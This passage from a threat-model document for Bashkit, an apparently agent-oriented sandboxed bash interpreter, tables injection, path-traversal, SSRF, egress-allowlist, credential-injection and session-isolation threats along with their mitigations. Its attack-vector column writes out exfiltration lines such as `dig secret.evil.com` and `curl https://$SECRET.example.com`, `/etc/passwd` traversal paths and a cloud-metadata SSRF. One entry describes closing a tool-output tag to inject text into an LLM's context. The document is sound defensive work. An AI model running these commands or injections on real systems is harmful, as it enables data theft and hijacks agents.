| TM-INJ-025 | Reference host-command bridge re-parses arguments | Joining parsed arguments into `sh -c` / `cmd /C` turns quoted metacharacters back into host-shell syntax | The adoption bridge launches a concrete executable and passes every caller argument as a separate argv value; regression covers Unix and Windows shell metacharacters | **MITIGATED** |
| TM-INJ-026 | Redirect target re-expansion | A target like `> $v` (or `> out-*`) is expanded (split, globbed) to decide whether it names one file; expanding it again later could run `$(...)` text held in a value or glob it twice | `resolve_split_redirect_targets` expands a target that may split once, refuses zero or several words as `ambiguous redirect` (status 1, nothing written), and replaces it with a quoted literal so later stages never expand it again; quoted targets (`> "b*"`) are never globbed. Regression: `redirect_target_expanded_once` | **MITIGATED** |

**Current Risk**: MEDIUM - Internal variable namespace injection (TM-INJ-009) needs remediation

| TM-INJ-009 | Internal variable namespace injection | Set `_NAMEREF_`, `_READONLY_`, etc. directly | Every write path (`set_variable`, `read`/`read -a`, `printf -v`, `local`, `declare`, `readonly`, `export`, `dotenv`, `unset`) checks `is_internal_variable()` and refuses internal-prefix names; `set` / `declare -p` filter them from listings (TM-INF-017) | **MITIGATED** |

| TM-INJ-011 | Cyclic nameref silent resolution | Cyclic namerefs (a→b→a) silently resolve after 10 iterations instead of erroring | `resolve_nameref()` tracks visited names in a `HashSet`; on cycle detection it returns the original name and the lookup sees no value | **MITIGATED** |
| TM-INJ-018 | `dotenv` internal variable prefix injection | `.env` file with `_NAMEREF_x=target` sets internal interpreter variables via `ctx.variables.insert()` | `Dotenv::execute` calls `is_internal_variable(&full_key)` and skips injected internal-prefix keys (`builtins/dotenv.rs:138`) | **MITIGATED** |
| TM-INJ-019 | `unset` removes readonly variables | `readonly X=v; unset X` removes the variable despite readonly attribute | `execute_unset_builtin` and `Unset` builtin both consult the `VarAttrs::READONLY` flag in the dedicated `var_attrs` map, emit `bash: unset: <name>: cannot unset: readonly variable`, and return exit 1. Every writer checks the flag, arrays included: `read -a`, `mapfile`, arithmetic, `getopts`, `for` and `select` could overwrite one until #3395 (`readonly_arrays_keep_their_elements`). Readonly functions keep their body, also after a snapshot (`readonly_functions_keep_their_body`) | **MITIGATED** |
| TM-INJ-020 | `declare` overwrites readonly variables | `readonly X=v; declare X=new` overwrites without error | `declare` assignment path consults `VarAttrs::READONLY` via `is_var_readonly()`, emits `bash: declare: <name>: readonly variable`, returns exit 1 | **MITIGATED** |
| TM-INJ-021 | `export` overwrites readonly variables | `readonly X=v; export X=new` overwrites without error | `export NAME=VALUE` consults `VarAttrs::READONLY` via `ShellRef::is_var_readonly()`, emits `bash: export: <name>: readonly variable`, returns exit 1 | **MITIGATED** |
| TM-INJ-022 | XML boundary break via tool output (`sanitizeOutput`) | When `sanitizeOutput` is enabled the JS adapters (anthropic, openai) wrap tool output in `<tool_output>…</tool_output>` markers. A script that emits `</tool_output>` in its stdout can close the marker early and inject arbitrary text into the LLM context, bypassing the boundary | Escape `&`, `<`, `>` in content before inserting between tags (`anthropic.ts`, `openai.ts` `formatOutput`). Both adapters re-cap expanded content without splitting XML entities; wrapper and truncation marker are additional framing. Tests: `ai-adapters.spec.ts`, "sanitizeOutput escapes </tool_output> in stdout" and "sanitizeOutput escapes & < > in stdout" for both adapters | **FIXED** |
| TM-INJ-023 | Template injection via `#each` data values | `template` builtin: data values containing template markers (`{{`, `#each`, or boundary `{` spliced across adjacent `{{.}}`) could be re-expanded as directives when interpolated | Pass current loop item (`{{.}}`) via render context instead of string-splicing into template source, advance UTF-8 block indices by char count, and cap cumulative output at 16 MiB (`builtins/template.rs`) | **FIXED** |
| TM-INJ-024 | Tool schema `$ref` bypass | A ToolDef uses local references for input constraints; direct-keyword-only validation accepts attacker-controlled parameters and invokes the host callback | `ToolRegistry` resolves local JSON Pointer references against the root schema before policy/callback execution and fails closed on invalid, external, unresolved, or cyclic references; `registry_resolves_local_schema_references_before_callback` proves rejected input never reaches the callback | **MITIGATED** |
| TM-INJ-027 | `failglob` error sentinel forged from script data | The `no match` refusal rode the expanded argument vector as a `\0ERR\0`-prefixed first word, so a word expanding to those bytes (`echo '<NUL>ERR<NUL>X'`) was read as a failed glob: exit 1, the word's own tail on stderr, and the rest of the command line abandoned (`ControlFlow::Abort`). The `$empty cmd` path never checked the prefix and ran the sentinel as a command name | The refusal travels out of band in `Interpreter::pending_failglob`, set by `expand_command_args` and taken at the dispatch site, so argument bytes can no longer spell it and both expansion paths are covered. Regression: `tests/integration/failglob_sentinel_tests.rs` | **FIXED** |

**TM-INJ-011** (mitigated): `interpreter/mod.rs::resolve_nameref` tracks visited names in a
`HashSet`; on cycle detection it returns the original name, so `${a}` looks up the (unset)
top-level variable rather than infinite-recursing. We do not emit Bash's exact
`circular name reference` warning, but the safety property, no hang, no stack overflow, no
silent traversal to a stale variable, is upheld. Regression tests:
`tests/threat_model_tests.rs::tm_inj_011_*`.

**TM-INJ-027** (fixed): the same in-band-marker mistake as TM-INJ-009, one channel over. The
`failglob` refusal was smuggled through the expanded argument vector -- `expand_command_args`
returned a single word prefixed `\0ERR\0` and the dispatch site matched that prefix on
`args.first()`. Script data reaches that channel verbatim, so `echo '<NUL>ERR<NUL>X'` forged the
refusal and chose the command's exit code, put its own tail on stderr and abandoned the rest of
the line; `$empty '<NUL>ERR<NUL>X'`, which promotes the first argument field to the command name,
bypassed the check entirely. `archive_fuzz` surfaced it as a phantom stderr leak: the crash unit
began with those bytes, so `echo '<unit>' | gzip | gunzip` returned the payload on stderr with an
empty stdout. The remedy matches TM-INJ-009's -- the diagnostic now lives in a dedicated
`pending_failglob` field rather than in data the script controls, cleared before each command's
own argument expansion so an abort cannot strand it for the next one. A new diagnostic that has
to cross an expansion boundary takes the same route; never a prefix on a word.

**TM-INJ-009 / TM-INJ-018** (mitigated): historically the interpreter recorded attributes via
magic prefixes (`_NAMEREF_*`, `_READONLY_*`, `_INTEGER_*`, `_UPPER_*`, `_LOWER_*`,
`_ARRAY_READ_*`, `_SHIFT_COUNT`, `_SET_POSITIONAL`) inside the shared `variables` HashMap,
letting scripts (or `.env` files) forge attributes by writing the prefixed key directly.
Attributes now live in a dedicated `var_attrs: HashMap<String, VarAttrs>` bitset and namerefs
in a dedicated `namerefs` map, unreachable from bash, so even a key slipping past the filter
could not influence interpreter behavior. `is_internal_variable()` still rejects the legacy
prefixes on every write path (`set_variable`, `read`, `printf -v`, `local`, `declare`,
`readonly`, `export`, `dotenv` at `builtins/dotenv.rs:138`, `unset`) as defense-in-depth (and
to suppress confusing `echo $_NAMEREF_x` output), and `set` / `declare -p` filter them from
listings (TM-INF-017). Regression tests: `tests/integration/security_audit_pocs.rs`
(declare/readonly/export/local cannot inject legacy markers),
`tests/integration/threat_model_tests.rs::tm_inj_009_*`, and
`tests/integration/threat_model_tests.rs::tm_inj_018_dotenv_rejects_internal_prefixes`.

#### 4.2 Path Injection

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INJ-004 | Null byte | `cat "file\x00/../etc/passwd"` | Rust strings no nulls | **MITIGATED** |
| TM-INJ-005 | Path traversal | `../../../../etc/passwd` | Path normalization | **MITIGATED** |
| TM-INJ-006 | Encoding bypass | URL/unicode encoding | PathBuf handles | **MITIGATED** |
| TM-INJ-010 | Tar path traversal within VFS | `tar -xf` with `../../../etc/passwd` entry names | `archive.rs` rejects entries whose absolute name escapes the extract base or whose resolved path doesn't `starts_with(&extract_base)`, returning `tar: <name>: path traversal blocked` and exit 1 | **MITIGATED** |
| TM-INJ-017 | Unzip path traversal within VFS | `unzip` with `../../../etc/passwd` entry names in custom BKZIP format | `zip_cmd.rs::validate_extract_entry_path` rejects any path component that is `ParentDir`, `RootDir`, `Prefix`, or `CurDir` and surfaces `unzip: invalid archive entry path: <name>` | **MITIGATED** |

**TM-INJ-010** (mitigated): see table. Regression tests:
`builtins::archive::tests::test_tar_extract_path_traversal_dotdot_blocked`,
`…_absolute_blocked`, `…_dir_dotdot_blocked`.

**TM-INJ-017** (mitigated): see table. Regression test:
`builtins::zip_cmd::tests::test_unzip_rejects_path_traversal_entries`.

**Current Risk**: LOW - Rust's type system prevents most attacks; tar traversal is VFS-contained

#### 4.3 XSS-like Issues

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-INJ-007 | HTML in output | Script outputs `<script>` and caller renders stdout/stderr in a web UI | Caller must HTML-escape rendered output and use a restrictive Content Security Policy | **CALLER RISK** |
| TM-INJ-008 | Terminal escape | ANSI escape sequences | Caller should sanitize | **CALLER RISK** |

**Current Risk**: LOW - Bashkit does not render output itself; embedding UIs own display sanitization.

**Caller Responsibility** (TM-INJ-007, TM-INJ-008): HTML-escape and strip terminal escapes
from `result.stdout`/`stderr` before display.

---

### 5. Network Security

#### 5.1 DNS Manipulation

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-NET-001 | DNS spoofing | Resolve to wrong IP | No DNS resolution | **MITIGATED** |
| TM-NET-002 | DNS rebinding | Rebind after allowlist check | Literal host matching + `PrivateIpFilteringResolver` filters private and reserved IPs at connect time, including IPv4 TEST-NET and IPv6 documentation ranges | **MITIGATED** |
| TM-NET-003 | DNS exfiltration | `dig secret.evil.com` | No DNS commands | **MITIGATED** |

**Current Risk**: NONE. Implementation: `network/allowlist.rs::matches_pattern()`, allowlist
matches literal host strings exactly, never resolved IPs; no DNS lookup.

#### 5.2 Network Bypass

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-NET-004 | IP instead of host | `curl http://93.184.216.34` | Literal IP blocked unless allowed | **MITIGATED** |
| TM-NET-005 | Port scanning | `curl http://internal:$port` | Port must match allowlist | **MITIGATED** |
| TM-NET-006 | Protocol downgrade | HTTPS → HTTP | Scheme must match | **MITIGATED** |
| TM-NET-007 | Subdomain bypass | `evil.example.com` | Exact host match | **MITIGATED** |
| TM-NET-015 | Domain allowlist scheme bypass | Changing HTTPS to HTTP | URL patterns require the same scheme | **MITIGATED** |
| TM-NET-016 | Domain allowlist port bypass | Changing the destination port | URL patterns require the same effective port | **MITIGATED** |
| TM-NET-017 | Wildcard subdomain exfiltration | `curl https://$SECRET.example.com` | Wildcards not supported; exact domain match only | **MITIGATED** |

**Current Risk**: LOW - Strict allowlist enforcement

#### 5.3 HTTP Attack Vectors

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-NET-008 | Large response DoS | `curl https://evil.com/huge.bin` | Response size limit (10MB) | **MITIGATED** |
| TM-NET-009 | Connection hang | Server never responds | Connection timeout (10s default, user-configurable, clamped 1s-10min) | **MITIGATED** |
| TM-NET-010 | Slowloris attack | Slow response dripping | Read timeout (30s default, user-configurable, clamped 1s-10min) | **MITIGATED** |
| TM-NET-011 | Redirect bypass | `Location: http://evil.com` | Redirects not auto-followed | **MITIGATED** |
| TM-NET-012 | Chunked encoding bomb | Infinite chunked response | Response size limit (streaming) | **MITIGATED** |
| TM-NET-013 | Gzip bomb / Zip bomb | 10KB gzip → 10GB decompressed | Auto-decompression disabled | **MITIGATED** |
| TM-NET-014 | DNS rebind via redirect | Redirect to rebinded IP | Manual redirect requires allowlist check | **MITIGATED** |
| TM-NET-033 | Host proxy leakage | `HTTP_PROXY`/`HTTPS_PROXY` env vars, or the JVM's proxy settings in the Java binding, route sandboxed traffic through host proxy | `.no_proxy()` on reqwest builder; `HttpClient.Builder.NO_PROXY` in the Java binding's JDK transport (`NetworkTest.jvmProxySettingsAreIgnored`) | **MITIGATED** |
| TM-NET-018 | JSON body injection | `http POST url name='x","admin":true'` via unescaped string formatting | Use `serde_json` for JSON construction | **MITIGATED** |
| TM-NET-019 | Query param injection | `http GET url q=='foo&admin=true'` injects extra params | URL-encode via local x-www-form-urlencoded encoder | **MITIGATED** |
| TM-NET-020 | Form body injection | `http --form POST url user='x&role=admin'` injects extra fields | URL-encode via local x-www-form-urlencoded encoder | **MITIGATED** |
| TM-NET-021 | Bot identity spoofing | Forge requests as a trusted bot | Ed25519 request signing (bot-auth feature, [Request Signing](request-signing.md)) | **MITIGATED** (opt-in) |
| TM-NET-022 | IPv4-mapped IPv6 SSRF bypass | AAAA record returns `::ffff:127.0.0.1`, `::ffff:10.0.0.1`, `::ffff:169.254.169.254`, etc., embedded v4 address would re-enter the v4 address space at the kernel/socket layer, but the v6 branch of `is_private_ip` only inspected `is_loopback`/`is_unspecified`/`fd00::/8`/`fe80::/10`, treating everything else as public | `is_private_ip` normalizes IPv4-mapped (`::ffff:0:0/96`) and IPv4-compatible (`::a.b.c.d`) v6 forms back to v4 via `Ipv6Addr::to_ipv4_mapped()` and applies the v4 classifier (`is_private_ipv4`). Tested via `test_is_private_ip_v4_mapped_v6_*` cases for loopback, RFC1918, AWS metadata (169.254.169.254), CGNAT, unspecified, public, and IPv4-compatible. Mitigation reaches both the v6 connect-time `PrivateIpFilteringResolver` and the URL/precheck path. | **FIXED** (#1569) |
| TM-NET-023 | HTTP-handler SSRF via fail-open precheck and rebind window | `HttpClient::check_private_ip` returned `Ok(())` on URL-parse failures and on URLs with no host, letting malformed targets reach the connect path with no IP filter. Custom `HttpTransport` implementations are doubly exposed because they don't get reqwest's connect-time `PrivateIpFilteringResolver`, even a successful precheck leaves a rebind window between validation and the moment the handler opens its own socket. | (1) `check_private_ip` now fails closed on malformed URLs and on URLs with no host. The direct-IP branch and the successful-DNS branch remain fail-closed against private addresses (including the v4-mapped IPv6 forms covered by TM-NET-022). Tested via `test_check_private_ip_fails_closed_on_invalid_url`, `test_check_private_ip_fails_closed_on_no_host`, `test_check_private_ip_blocks_literal_private_ip`, `test_check_private_ip_blocks_metadata_via_v4_mapped_v6`. (2) The `HttpTransport` trait doc explicitly assigns SSRF responsibility to network-dialing custom transports and points them at `bashkit::network::is_private_ip` for the same classifier the default reqwest path uses; `HttpTransportRequest.pinned_addrs` additionally forwards the precheck's resolve-then-check result so transports (and host egress boundaries behind them) can pin the validated addresses and close the rebind window (see [HTTP Transport](http-transport.md)). DNS-lookup errors at the precheck still pass through (fail-open by design, the rebind / connect-time threat is the handler's responsibility, and failing closed there breaks legitimate `before_http` hook flows that intentionally target unresolved hostnames). A transport that resolves names itself reports them through `HttpTransport::resolve`, and bashkit checks them for the final URL; on wasm, which has no DNS, a request is denied without that answer (`addresses_from_the_transport_are_checked`, `the_transport_resolves_only_the_final_host`). | **MITIGATED** (#1570) |
| TM-NET-028 | Repeated curl data parts bypass the request-body cap | Many individually valid `-d`/`--data-*` values, file reads, encoding expansion, and inserted `&` separators combine into an oversized allocation/request | One ordered aggregate uses checked appends; every separator and encoded byte counts toward the 10 MB cap; file metadata is compared with remaining capacity before VFS reads. Exact-boundary and one-byte-over tests cover the invariant. | **MITIGATED** |
| TM-NET-029 | Private IP behind a v4-embedding or reserved v6/v4 form | Allowlisted host returns AAAA `64:ff9b::a9fe:a9fe` (NAT64), `2002:7f00:1::` (6to4), or A in `0.0.0.0/8`, `198.18.0.0/15`, multicast, `240.0.0.0/4` | `is_private_ip` classifies NAT64/6to4 by the embedded v4 address and blocks all non-global special-purpose ranges (Teredo, local-use NAT64, site-local, multicast) at pre-resolve and connect time | **MITIGATED** |
| TM-NET-030 | Embedded CLI egress bypass | `fetchkit fetch`/`mk extract URL` open their own sockets, follow redirects off the allowlist, or read host proxy env | Both commands (`contrib/markkit`, `contrib/fetchkit`) route every hop (redirects, discovery probes, API subrequests) through the sandbox `HttpClient`; no upstream TLS stack is linked; `--allow-env-proxy` refused ([markkit and fetchkit Commands](../integrations/markkit-fetchkit-commands.md)) | **MITIGATED** |
| TM-NET-031 | Script-chosen Host carries injected credentials to another vhost | `curl -H 'Host: other.example' https://approved.example/` reaches the vhost named by Host on the approved IP, with credentials injected for the approved name | `HttpClient::request_with_timeouts` drops caller `Host`, `Content-Length`, `Transfer-Encoding`, connection and proxy headers (`network::HOST_OWNED_HEADERS`, shared with the CPython HTTP bridge) before hooks, credential injection and transport dispatch. Regressions: `test_caller_host_owned_headers_are_dropped`, `script_cannot_redirect_credentials` | **MITIGATED** |
| TM-NET-032 | Ambiguous path encoding escapes a path-scoped allow or credential rule | Downstream routing can interpret encoded separators after one or more decoding passes | Path-scoped patterns refuse malformed escapes and encoded slashes, backslashes, and percent signs. This prevents additional escapes from forming in later decoding passes. Host-wide patterns allow any path. Regression tests cover encoded separators, encoded percent signs, and malformed escapes. | **MITIGATED** |
| TM-NET-034 | URL parser-differential SSRF, IPv6 literal bypass, or `allow_all` private-IP/scheme bypass | `https://allowed.com\@evil.com/` splits authority differently in WHATWG vs RFC 3986 custom transports; bracketed IPv6 literals (`[::1]`, `[::ffff:169.254.169.254]`) failed `host_str().parse::<IpAddr>()`; `allow_all()` skipped URL parsing, private-IP blocking, and `http`/`https` scheme checks | Reject raw backslashes in the authority before parsing, strip `#fragment`, and dispatch canonical `url::Url` strings to both `HttpTransportRequest` and `reqwest`; match `parsed.host()` (`Host::Ipv4` / `Host::Ipv6`) in `NetworkAllowlist::check` and `HttpClient::check_private_ip`; enforce `block_private_ips` and `http`/`https` before `allow_all` fast return; expand `is_private_ip` for IPv6 special-purpose ranges (`::2`..`::ffff`, `::ffff:0:0:0/96`, `2001:2::/48`, `2001:10::/28`, `2001:20::/28`, `3fff::/20`, `5f00::/16`). Regressions: `test_ipv6_literals_blocked_in_allowlist_check`, `test_allow_all_enforces_private_ip_and_http_scheme`, `test_authority_backslash_rejected`, `test_custom_transport_receives_canonical_url_and_rejects_backslash`, `test_check_private_ip_blocks_bracketed_ipv6_literals` | **MITIGATED** |
| TM-NET-035 | Bot-auth signature header smuggling, uncanonicalized `@target-uri`, and duplicate-header credential placeholder bypass | Scripts pass caller `Signature`/`Signature-Input`/`Signature-Agent` headers alongside RFC 9421 signing, pass fragments/userinfo in `@target-uri`, or send duplicate `Authorization` headers to bypass the single-occurrence placeholder guard | Strip caller `signature`, `signature-input`, and `signature-agent` headers when bot-auth is enabled; strip fragment and userinfo before signing `@target-uri` with saturating expiry; count credential placeholder occurrences across all matching headers in the request before substituting. Regressions: `test_bot_auth_strips_caller_signature_headers`, `test_placeholder_refused_across_duplicate_headers` | **MITIGATED** |
| TM-NET-036 | Java binding: rebind between the check and the JDK transport's connect | An allowed host name resolves to a public IP for the check, then to a private one when `java.net.http` resolves it again to connect | The guest asks Java for the addresses (`HttpTransport.resolve`), refuses private ones itself (`NetworkTest.namesWithPrivateAddressesAreRefused`) and hands the checked ones on as `Request.addresses()`. `java.net.http` can't be told which address to use; the JVM caches lookups for 30 s by default, which leaves a gap only when that cache is off or just expired. Embedders that need more pass an `HttpTransport` that connects to `addresses()` (OkHttp `Dns`, Apache HttpClient `DnsResolver`) or constrain egress below the JVM | **PARTIAL** |
| TM-NET-038 | Bundled roots override the host's trust decision | A host narrows or empties its certificate store, and the client trusts the bundled Mozilla roots instead | The system store is used whenever it has any certificate. Bundled roots apply only on Linux when the default locations hold none; a store named by `SSL_CERT_FILE`/`SSL_CERT_DIR` that yields nothing is an error (`network/bundled_roots.rs`). Emptying the default locations does not disable HTTPS: use the URL allowlist, which applies either way | **MITIGATED** |
| TM-NET-039 | Command callbacks skip the allowlist | A script gives a URL to a command written in Python or JavaScript, which opens it with `requests` or `fetch`: no allowlist, no block on private addresses | `ctx.http` gives callbacks the client of their shell, with allowlist, credentials, hooks and limits, and without following redirects; it is null in a shell without `network`. `ctx.fetch` in Node stays the global `fetch` and the docs say so. A callback is host code and can still use any other client. Tests: `test_callback_http.py`, `callback-http.spec.ts` | **MITIGATED** (caller) |
| TM-NET-040 | Recorded HTTPS traffic is decrypted later | An observer stores the traffic of `curl`/`wget` and breaks the elliptic-curve key exchange when that becomes possible | The default backend `aws-lc-rs` offers the hybrid X25519MLKEM768 key exchange first, and wins when `ring` is enabled too. A server without it negotiates a curve, and builds with only `ring`, or with a provider that the embedder installed, offer what that provider has. Tested via `threat_https_offers_post_quantum_key_exchange_first` | **MITIGATED** (where the server supports it) |
| TM-NET-041 | curl/wget options that multiply, prolong or misdirect a transfer | `--retry 1000000 --retry-delay 1` holds the shell without an execution timeout; many URLs collect more output than one response may have; `-OJ` or `--content-disposition` lets a server choose the name `../../etc/passwd`; `--proto-redir`, `-L` or a retry reaches a URL that was not checked; `-u` or a cookie follows a redirect to another host | Pauses between retries end after `CURL_MAX_RETRY_WAIT_SECONDS` together or at the execution deadline; the output of all URLs together has the response cap; a name from a server is cut to its last component; every hop and attempt goes through the same allowlist check; credentials and cookies are dropped at another origin. Regressions: `curl_option_tests` | **MITIGATED** |

**Current Risk**: LOW - Multiple mitigations in place

**Bot-auth signing** (feature `bot-auth`): When configured, all outbound HTTP requests from curl/wget/http builtins are transparently signed with Ed25519 per RFC 9421. Signing is non-blocking, failures send requests unsigned. See [Request Signing](request-signing.md).

#### 5.4 Credential Injection

Per-host HTTP credentials injected by the embedding host without exposing the
secret to the script. See [Credential Injection](credential-injection.md).

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-NET-024 | Real credential exposed to script | Script reads an env var to recover the secret | Injection mode never puts the secret in the script environment; placeholder mode exposes only a random opaque placeholder, replaced on the wire | **MITIGATED** |
| TM-NET-025 | Injected credential exfiltrated to unapproved host | Script sends the credential/placeholder to an attacker host | Literal private addresses require explicit network opt-in. Injection scoped to allowlist `scheme+host+port+path-prefix` patterns; placeholder substitution only fires for matching destinations, and the allowlist blocks unapproved hosts | **MITIGATED** |
| TM-NET-026 | `Authorization` header spoofing | Script sets a competing same-name header to impersonate a credential | Overwrite semantics, injected headers replace script-set same-name headers before dispatch | **MITIGATED** |
| TM-NET-027 | Injected credential leak in errors/traces | Credential value surfaces in an error message or trace log | Values redacted on all error paths (extends TM-INF-015); traces show `[CREDENTIAL]` / `[CREDENTIAL_PLACEHOLDER]`; the `Credential` `Debug` impl redacts header values. Tested by `test_credential_debug_redacts` and `test_placeholder_does_not_leak_raw_credential` | **MITIGATED** |
| TM-NET-037 | Java host code sees injected credentials | A custom Java `HttpTransport` receives requests with credentials injected, and `beforeHttp` hooks see them | By design: transports and hooks are embedder code, like `HttpTransport` and `before_http` in Rust. The default transport sends a request only to the URL the grants allowed | **ACCEPTED** |

**Accepted risks (v1):** an approved host that reflects the `Authorization`
header in its response body (echo attack) is out of scope, limit approved hosts
to trusted APIs; response scrubbing via `after_http` is future work. Placeholder
strings reveal that a credential *exists* (not its value), accepted metadata
leakage.

**Current Risk**: LOW, injection is scoped to the allowlist and values are
redacted everywhere they could surface.

#### 5.5 Availability (Fail-Open Auth)

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-AVAIL-001 | Optional auth failure blocks legitimate requests | A transient signing or credential-injection failure (missing placeholder, callback error, key load failure) hard-fails an otherwise valid request | **Non-blocking by design**: bot-auth signing and credential injection fail open, on failure the request is sent unsigned / without the credential rather than aborted. The security enforcement (allowlist, SSRF precheck) still runs; only the *optional* auth augmentation is skipped. Accepted trade-off: availability over strict auth attachment, since the destination enforces its own authn. See [Request Signing](request-signing.md), [Credential Injection](credential-injection.md) | **ACCEPTED** |

**Implementation**: `network/client.rs`, `DEFAULT_MAX_RESPONSE_BYTES` 10MB, timeouts default
30s / connect 10s, clamped to [1s, 10min] (TM-NET-008/009/010); `redirect(Policy::none())`
(TM-NET-011/014); `.no_gzip().no_brotli().no_deflate()` (TM-NET-013); `.no_proxy()`
(TM-NET-033); `read_body_with_limit()` streams and checks size per chunk (TM-NET-008/012).

#### 5.4 HTTP Client Mitigations

| Mitigation | Implementation | Purpose |
|------------|---------------|---------|
| URL allowlist | Pre-request validation | Prevent unauthorized destinations |
| Response size limit | Streaming with byte counting | Prevent memory exhaustion |
| Connection timeout | 10s default (user-configurable via `--connect-timeout`) | Prevent connection hang |
| Read timeout | 30s default (user-configurable via `-m`/`-T`) | Prevent slow-response DoS |
| Timeout clamping | All timeouts clamped to [1s, 10min] | Prevent resource exhaustion |
| No auto-redirect | Policy::none() | Prevent redirect-based bypass |
| No auto-decompress | no_gzip/no_brotli/no_deflate | Prevent zip bomb attacks |
| Content-Length check | Pre-download validation | Fail fast on huge files |
| Aggregate request-body cap | Checked append plus pre-read file metadata validation | Prevent repeated data options and encoding expansion from exceeding 10 MB |
| User-Agent controlled | HttpClient defaults to "bashkit/*"; curl builtin defaults to "curl/8.7.1" and honors explicit overrides | Identify non-builtin requests while matching curl wire behavior |

#### 5.5 Cryptographic Material Security

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-CRY-001 | Bot-auth private key recovery from process memory | Core dump, heap inspection, `/proc/<pid>/mem` after key use | `BotAuthConfig` zeroizes Ed25519 seed in `Drop`; debug output redacts key material | **MITIGATED** |
| TM-CRY-002 | RSA private key recovery via timing sidechannel (Marvin Attack, RUSTSEC-2023-0071) | Peer measures timing of RSA private-key operations during SSH public-key auth and recovers the key | `Cargo.lock` resolves `rsa` 0.10.0 (constant-time `crypto-bigint` arithmetic and PKCS#1 v1.5 implicit rejection; `RUSTSEC-2023-0071` patched in `>= 0.10.0`). Exposure is confined to the opt-in `ssh` feature (`russh`/`ssh-key`); Ed25519 keys avoid RSA altogether | **MITIGATED** |

**Current Risk**: LOW - Key material remains process-resident while configured, but is now explicitly zeroized on drop.

**TM-CRY-002 status**: `rsa` is pulled in transitively by `russh`, which is an
optional dependency behind the `ssh` feature (`ssh = ["russh"]`); default builds
never compile it. RustSec marked `RUSTSEC-2023-0071` patched in `>= 0.10.0` once
`rsa` 0.10.0 shipped constant-time modular arithmetic and PKCS#1 v1.5 implicit
rejection, and `./Cargo.lock` resolves `rsa` 0.10.0. The temporary suppression
was retired from `deny.toml` and `scripts/audit-lockfiles.sh`. Callers who
enable `ssh` can still prefer Ed25519 keys to avoid RSA code paths entirely.

#### 5.6 curl/wget Security Model

**Request Flow**:
1. URL allowlist check BEFORE any network I/O, scheme, literal host, port, path prefix must match; deny → "access denied" (exit 7)
2. Connect with timeout (10s TCP + TLS); failure → "request failed" (exit 1)
3. Content-Length pre-check, header > 10MB aborts early ("response too large", exit 63)
4. Stream response with size limit, abort if accumulated bytes > 10MB (exit 63)
5. Redirects (curl only with `-L`): each Location URL re-checked against allowlist from step 1; at most 10 redirects (wget 20), fewer with `--max-redirs`

**Exit Codes**:
- 0: Success
- 1: General error
- 2: Unknown, unsupported or malformed option
- 3: URL malformed
- 7: Access denied (allowlist)
- 22: HTTP error (with -f flag)
- 28: Timeout
- 47: Max redirects exceeded
- 63: Response too large

#### 5.7 Domain Egress Allowlist Design Rationale

Bashkit's network allowlist uses **literal host matching**: the virtual equivalent of
SNI (Server Name Indication) filtering on TLS client-hello headers. This is the same
approach used by production sandbox environments (e.g., Vercel Sandbox) for egress
control.

**Why not DNS-based filtering?**
Scripts can hardcode IP addresses, bypassing any DNS-level controls entirely.

**Why not IP-based filtering?**
A single IP address can host many domains (shared hosting, CDNs, cloud load balancers).
Blocking/allowing by IP is too coarse-grained.

**Why not an HTTP proxy?**
Proxies only work for HTTP traffic and require applications to be configured to use them
(or respect `HTTP_PROXY` env vars). They don't cover other TLS-based protocols like
database connections.

**Why literal host / SNI matching?**
SNI filtering inspects the `server_name` extension in the TLS client-hello, which the
client must send in cleartext before encryption begins. This works for all TLS traffic
regardless of protocol. Since bashkit controls the HTTP layer and provides no raw socket
access, literal host matching in the allowlist achieves equivalent coverage, every
outbound connection goes through the `HttpClient`, wh**URL matching (TM-NET-015, TM-NET-016)**

`NetworkAllowlist::allow("https://api.example.com/")` permits paths on
that exact host over HTTPS on port 443. HTTP and non-default ports require
separate URL patterns. A path in the pattern further restricts requests.

 a URL is permitted
if it matches **either** a domain rule or a URL pattern.

**Wildcard subdomains:**
Wildcard patterns (e.g., `*.example.com`) are deliberately **not supported**. They enable
data exfiltration by encoding secrets in subdomains: `curl https://$SECRET.example.com`.
Only exact domain matches are allowed (TM-NET-017).

---

### 6. Multi-Tenant Isolation

#### 6.1 Cross-Session Access

| ID | Threat | Attack Vector | Mitigation | Status |
|----|--------|--------------|------------|--------|
| TM-ISO-001 | Shared filesystem | Access other session's files | Separate Bash instances with separate FS | **MITIGATED** |
| TM-ISO-002 | Shared memory | Read other session's data | Rust memory safety, per-instance state | **MITIGATED** |
| TM-ISO-003 | Aggregate same-process resource starvation | Concurrent sessions exhaust shared workers, VM threads, CPU, or memory despite per-instance limits | TypeScript steps use asynchronous process-wide admission (TM-TS-028); per-instance limits contain each request. Residual: CPU-bound Python still holds one Tokio worker (TM-PY-039), and same-process CPU/memory are not hard-isolated | **PARTIAL** |
| TM-ISO-004 | Cross-session env pollution via jq | `std::env::set_var()` in jq modifies process-wide env, visible to concurrent sessions | Custom `$__bashkit_env__` jaq context variable replaces `std::env` access | **FIXED** |
| TM-ISO-007 | Alias leakage | Aliases defined in session A visible in session B | Per-instance alias HashMap | **MITIGATED** |
| TM-ISO-008 | Trap handler leakage | Trap from session A fires in session B | Per-instance trap HashMap | **MITIGATED** |
| TM-ISO-009 | Shell option leakage | `set -e` in session A affects session B | Per-instance SHOPT_* variables | **MITIGATED** |
| TM-ISO-010 | Exported env var leakage | `export` in session A visible in session B | Per-instance env HashMap | **MITIGATED** |
| TM-ISO-011 | Array leakage | Indexed/associative arrays cross sessions | Per-instance array HashMaps | **MITIGATED** |
| TM-ISO-012 | Working directory leakage | `cd` in session A changes session B's cwd | Per-instance `cwd: PathBuf` | **MITIGATED** |
| TM-ISO-013 | Exit code leakage | `$?` from session A visible in session B | Per-instance `last_exit_code` | **MITIGATED** |
| TM-ISO-014 | Concurrent variable leakage | Race condition leaks vars between parallel sessions | Per-instance state, no shared mutables | **MITIGATED** |
